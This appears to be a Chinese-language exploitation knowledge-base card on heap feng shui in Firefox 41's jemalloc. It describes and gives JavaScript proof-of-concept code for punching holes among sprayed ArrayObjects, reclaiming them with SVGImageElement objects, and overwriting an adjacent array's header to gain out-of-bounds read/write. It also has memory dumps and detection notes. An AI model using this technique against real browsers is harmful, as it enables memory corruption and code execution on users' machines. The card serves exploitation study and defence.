---
id: binary-pwn-browser-firefox-jemalloc-hole-punch-dom-reclaim-arrayobject-metadata-oob
title: Firefox jemalloc 风水：ArrayObject 隔块释放打洞后 GC 回收，用 256B 带虚表 DOM 对象（SVGImageElement）占洞，借其上的溢出覆写相邻 ArrayObject 的 ObjectElements 头（length 改 0x666）得越界读写数组
type: scenario
domain: binary
path: binary/pwn/browser
technique: firefox-jemalloc-hole-punch-objectelements-metadata-overwrite-oob
tags:
- pwn
- browser
- firefox
- spidermonkey
- jemalloc
- heap-grooming
- heap-overflow
- oob
- objectelements
- arrayobject
- javascript
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-20'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1444
  verified_at: '2026-12-21T00:07:37+08:00'
  notes: 已对照原文核对：隔块 delete+GC 打洞（0xe5e5e5e5 空洞）、symbol -dv 256 选 SVGImageElement 占洞、溢出覆写相邻 ArrayObject 的 ObjectElements 头为 0x666、按 length>500 找到 index 31147 与 WinDBG 交替布局均与原文一致；无受影响版本声明，未设。重跑 dedup：与 arrayobject 堆喷卡互呈 likely_duplicate 为启发式（tag_overlap 0.6154 + cos 0.9011，文本重叠低），实为 5.1 vs 5.2 相邻不同原语，均保留。卡内无比赛/会议/作者/团队名。
url: /docs/binary/pwn/browser/binary-pwn-browser-firefox-jemalloc-hole-punch-dom-reclaim-arrayobject-metadata-oob/
draft: false
kb_aliases:
- jemalloc 风水
- ObjectElements 头覆写
- ArrayObject length 扩大 OOB
- 隔块 delete 打洞
- SVGImageElement 占洞
- 相邻 ArrayObject 越界
- jemalloc hole punch
- heap feng shui javascript
- 0x666 length
---

## 一句话结论

先用 ArrayObject 堆喷铺满 jemalloc 256 字节大小类，隔块 `delete`（置 `null`/`undefined`）再触发 GC 回收打出空洞，然后用同大小类、带 vtable 的 DOM 对象（如 `mozilla::dom::SVGImageElement`，0x100 字节）占回空洞，形成“ArrayObject | DOM 对象 | ArrayObject | DOM 对象”交替布局；当该 DOM 对象上存在（受控或半受控的）线性溢出时，溢出会覆盖紧随其后的 ArrayObject 的 16 字节 ObjectElements 头，把 initializedLength/capacity/length 改成 0x666，脚本用 `container[i].length > 500` 即可找出被改坏的数组，从此越过原来的 30 个元素索引到相邻 DOM 对象，得到越界读写数组。

## 原理

- **jemalloc 2（mozjemalloc）**：分配按大小类（bins：2,4,8,16,32,48,…,512,1024,2048）向上取整；每个 bin 管若干 run，run 是若干虚拟页切成的 region 数组；空闲 region 按 LIFO 复用。释放后的 region 会被填 `0xe5e5e5e5`（旧版 `0xa5a5a5a5`，59.0 仍是 0xe5），所以空洞表现为 0xe5 填充。
- **打洞**：对 256 类里已喷好的 ArrayObject 隔块 `delete(container[i]); container[i] = null; container[i] = undefined;`，触发 GC 把 elements 缓冲（0x100 的 region）释放回 bin 的空闲链；`jerun` 里能看到 used/free 交替，free region 首 dword 为 `0xe5e5e5e5`。
- **占洞**：紧接着分配同大小类的对象，LIFO 使其落进刚释放的空洞。选受害者：用 shadow 的 `symbol -dv 256` 找带 vtable、大小 256 的 DOM 类，命中 `mozilla::dom::SVGImageElement (vtable: yes)`；用 `document.createElementNS("http://www.w3.org/2000/svg", "image")` 创建，首 dword 是 xul 的 SVGImageElement vftable 指针（WinDBG 符号 xul!mozilla::dom::SVGImageElement::vftable）。
- **为什么能变 OOB**：ArrayObject 的 elements 缓冲是 `[flags][initlen][capacity][length][slot0..slot29]`，整块 0x100。溢出从相邻对象写进这 16 字节头后，JS 层的 `length`、`capacity` 被放大（原文假设全改成 0x666），引擎按这个 length 做索引，`pwned[30]` 起就映射到下一个 region（受害 DOM 对象）的字段 —— JS 可越界读（double jsval）也可越界写。
- **交替布局证据**（原文 WinDBG）：region 000 首 dword 为 0（ArrayObject 的 flags），region 001 首 dword `0x69e0cf70`（WinDBG 符号 xul!mozilla::dom::SVGImageElement::vftable），region 002 又是 ArrayObject，如此交替；被改坏的数组头部变为 `00000000 00000666 00000666 00000666`，脚本打印 `[*] corrupted array found at index: 31147`。
- **为什么叫“风水”**：目标是把“溢出宿主”和“被改长度的 ArrayObject”按确定的相邻顺序放进同一 256 类 run；GC 与 LIFO 复用让空洞位置可预测。原文还提到 PresArena：CSS box 对象按类型维护空闲链表（类型安全复用，多数 UAF 难利用），而其他按大小复用的对象仍可这样摆。

## 触发条件

- Firefox 41.0.1 式（GGC + jemalloc，Windows x86 32 位构建）环境，页面可执行 JS。
- 存在位于 256 字节大小类附近、可由 JS 分配且带虚表（或会被溢出波及的相邻数据）的 DOM 对象，并且该 DOM 对象上有可从 JS 触发的溢出（原文以假设的 SVGImageElement 溢出演示通用方法，具体方法与偏移依版本而定）。
- 能完成 ArrayObject 堆喷（见关联卡）并能按需触发 GC。

## 利用步骤

1. 按 ArrayObject 堆喷卡喷 66000 个 256 字节 ArrayObject，铺满 256 类 run。
2. 隔位释放：`for (i = 0; i < spray_size; i += 2) { delete(container[i]); container[i] = null; container[i] = undefined; }`，再触发 GC → 偶数位成为空洞。
3. 用 SVG 命名空间的 `createElementNS(..., "image")` 逐洞回填 0x100 的 SVGImageElement；在每个对象创建后（或针对某个特定对象）触发假定的溢出，使相邻 ArrayObject 的 ObjectElements 头被覆盖成 0x666。
4. 遍历找 `container[i].length > 500` 的数组，记录 `pwned_index`。
5. 用 shadow `jerun <run地址>` 核对交替布局；之后 `pwned[30]`/`pwned[35]` 读相邻 DOM 对象的 vtable/自指针（泄漏卡），`pwned[30]` 还可写 vtable（EIP 卡）。

## PoC

```js
// 1) container 已由 ArrayObject 堆喷代码填好：spray_size = 66000，每数组 30 槽

// 2) 隔块释放在 256 类 run 里打洞，再触发 GC
for (var i = 0; i < spray_size; i += 2) {
    delete(container[i]);
    container[i] = null;
    container[i] = undefined;
}
var gc_ret = trigger_gc();       // 例如 canvas TOO_MUCH_MALLOC 路径

// 3) 0x100 的 DOM 对象（带 vtable）占洞；在分配后/指定对象上触发假定溢出
for (var i = 0; i < spray_size; i += 2) {
    container[i] = document.createElementNS("http://www.w3.org/2000/svg", "image");
    // container[i].some_vulnerable_method();   // 对每个对象触发溢出
}
// 或只对某个对象触发：container[1666].some_vulnerable_method();

// 4) 溢出把相邻 ArrayObject 的 16 字节头写成 0x666 后，按 length 找到它
var pwned_index = 0;
for (var i = 0; i < spray_size; i += 2) {
    if (container[i].length > 500) {
        log("[*] corrupted array found at index: " + i);
        pwned_index = i;
        break;
    }
}
```

内存示意（被改坏的 ArrayObject 与相邻 SVGImageElement）：

```
15b11300  00000000 00000666 00000666 00000666   ; flags, initlen, capacity, length（被溢出改写）
15b11310  45464645 ffffff81 47484847 ffffff81   ; index 0, 1
...
15b113f0  45464645 ffffff81 47484847 ffffff81   ; index 28, 29
15b11400  69e0cf70 69e0eba0 1a590ea0 00000000   ; index 30, 31 → 相邻 SVGImageElement 首 8 字节（vftable）
```

## 变体与关联

- 前置：[[binary-pwn-browser-firefox-arrayobject-in-array-jemalloc-tenuring-spray]]（堆喷）、[[binary-pwn-browser-firefox-canvas-ensuretarget-too-much-malloc-gc-trigger]]（按需 GC）。
- 后续：[[binary-pwn-browser-firefox-oob-arrayobject-dom-vftable-self-pointer-leak]]、[[binary-pwn-browser-firefox-oob-arrayobject-dom-vftable-overwrite-eip-control]]、[[binary-pwn-browser-firefox-fake-jsstring-uint32array-content-arbitrary-read]]。
- UAF 变体（原文一笔带过）：用 Uint32Array 回收被释放对象留下的 jemalloc region，把伪对象放在那里，同样去覆盖相邻堆喷 ArrayObject 的 metadata 头。
- 同族堆布局：[[binary-pwn-browser-firefox-jemalloc-heap-spray-unescape-array-random-padding-gc]]、[[binary-pwn-browser-firefox-mozjemalloc-formdata-heap-grooming]]。
- 变体：把“隔块打洞”改成“每 3 个释放 2 个”的连续两洞模式，可回填“DOM 对象 + Uint32Array(64) 内容”的三连布局（见伪字符串任意读卡）。

## 检测与防御

- 现代 Firefox 的 GGC/jemalloc 布局与 41.0.1 有差异，本卡偏移与数值以原文环境为准；通用教训是 JS 数组的元数据与数据放在一起时，任何相邻溢出都能放大为引擎级越界。
- 检测：短时间内批量 `delete` 数组 + 大量创建 SVG/DOM 元素；崩溃转储中出现 length 明显异常（如 0x666）的 ArrayObject 或 `0xe5e5e5e5` 空洞间夹着 DOM 对象。
- 防御：修复具体 DOM 溢出/UAF；引擎侧将 typed array/数组元数据与用户数据隔离、加强边界检查；浏览器开启站点隔离与堆隔离提高利用成本。
